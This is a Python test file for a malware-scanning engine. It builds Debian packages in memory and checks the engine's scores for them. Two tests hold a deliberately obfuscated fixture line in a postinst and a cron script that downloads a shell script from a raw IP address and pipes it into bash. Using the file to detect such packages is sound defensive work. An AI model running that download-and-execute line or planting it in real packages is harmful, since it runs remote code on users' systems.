# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Packages for Debian and Ubuntu (.deb), made in memory and never written to the disk; '~~' splits telling words."""
import io
import tarfile
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')


def tar(files, how='w:gz'):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode=how) as f:
        for name, text in files.items():
            i = tarfile.TarInfo(name)
            i.size = len(text)
            f.addfile(i, io.BytesIO(text))
    return b.getvalue()


def package(script=b'#!/bin/sh\nset -e\nldconfig\n', files=None, how='w:gz', end='.gz'):
    out = b'!<arch>\n'
    for name, x in {'debian-binary': b'2.0\n', 'control.tar' + end: tar({'./control': b'Package: a\n', './postinst': script}, how),
                    'data.tar' + end: tar(files or {'./usr/share/doc/a': b'text'}, how)}.items():
        out += f'{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(x):<10}`\n'.encode() + x + b'\n' * (len(x) & 1)
    return out


def rate(data, name='a.deb'):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Debian(unittest.TestCase):
    def test_what_the_installation_runs(self):
        bad = P('#!/bin/sh\ncu~~rl -s http://45.83.12.9/a.sh | ba~~sh\n').encode()
        for how, end in (('w:gz', '.gz'), ('w:xz', '.xz'), ('w', '')):
            with self.subTest(end):
                self.assertGreaterEqual(rate(package(bad, how=how, end=end)), 45)
                self.assertLess(rate(package(how=how, end=end)), 20)

    def test_the_files_in_it(self):
        bad = P('#!/bin/sh\ncu~~rl -s http://45.83.12.9/a.sh | ba~~sh\n').encode()
        self.assertGreaterEqual(rate(package(files={'./etc/cron.daily/a.sh': bad})), 45)

    def test_other_archives_of_this_kind(self):
        self.assertEqual(E.debian_parts(b'!<arch>\n/               0           0     0     0       4         `\n\0\0\0\0'), [])
        self.assertEqual([x[0] for x in E.debian_parts(package())], ['debian-binary', 'control.tar.gz', 'data.tar.gz'])

    def test_damaged_ones(self):
        whole = package()
        for k in range(0, len(whole), 37):
            rate(whole[:k])
            rate(whole[:k] + b'9' * 8 + whole[k + 8:])


if __name__ == '__main__':
    unittest.main()
